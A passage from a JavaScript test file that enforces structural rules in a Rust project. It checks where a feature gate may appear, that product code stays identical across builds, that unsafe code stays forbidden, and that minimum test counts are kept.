      assert.ok(!cfgAttrIgnore.test(text), `${rel} must not contain a cfg_attr ${ignoreWord} attribute`);
    }

    // INV-M4-04: product code is identical in both tiers.
    for (const [rel, text] of rsFiles) {
      if (rel.startsWith('src/')) {
        assert.ok(!text.includes('cfg(feature'), `${rel} must not contain cfg(feature ...)`);
      }
    }

    // INV-M4-03: exactly three tests are gated, in exactly two places.
    for (const [rel, text] of rsFiles) {
      if (rel === 'tests/m2_firewall_integration.rs' || rel === 'tests/chromium_playwright_e2e.rs') continue;
      assert.ok(!text.includes(FEATURE), `${rel} must not reference feature '${FEATURE}'`);
    }
    const chromium = rsFiles.get('tests/chromium_playwright_e2e.rs');
    const chromiumLines = chromium.split('\n');
    const crateGateIdx = chromiumLines.indexOf(`#![cfg(feature = "${FEATURE}")]`);
    const firstUseIdx = chromiumLines.findIndex((l) => l.startsWith('use '));
    assert.ok(crateGateIdx >= 0, 'chromium_playwright_e2e.rs must carry the crate-level feature gate');
    assert.ok(crateGateIdx < firstUseIdx, 'the crate-level feature gate must precede the first `use`');
    assert.ok(chromiumLines.includes('#![forbid(unsafe_code)]'), 'chromium target must keep forbid(unsafe_code)');
    assert.equal(chromium.split('cfg(feature').length - 1, 1, 'chromium target holds exactly one feature cfg');
    assert.ok((chromium.match(/#\[tokio::test\]/g) || []).length >= 2, 'chromium target must keep >= 2 tests');

    const m2 = rsFiles.get('tests/m2_firewall_integration.rs');
    const m2Lines = m2.split('\n');
    assert.equal(m2.split('cfg(feature').length - 1, 1, 'm2 must hold exactly one feature cfg attribute');
    const gateIdx = m2Lines.indexOf(FEATURE_CFG);
    assert.ok(gateIdx >= 0, `m2 must contain the exact attribute ${FEATURE_CFG}`);
    assert.equal(m2Lines[gateIdx + 1], '#[tokio::test]', 'm2 feature gate must sit directly above #[tokio::test]');
    assert.equal(
      m2Lines[gateIdx + 2],
      'async fn m2_live_chromium_playwright_e2e_dual_chokepoint_taint_canary_and_dom_hygiene() {',
      'm2 feature gate must apply only to the live Chromium test'
    );
    assert.ok((m2.match(/#\[tokio::test\]/g) || []).length >= 25, 'm2 must keep >= 25 tests');
  });
});
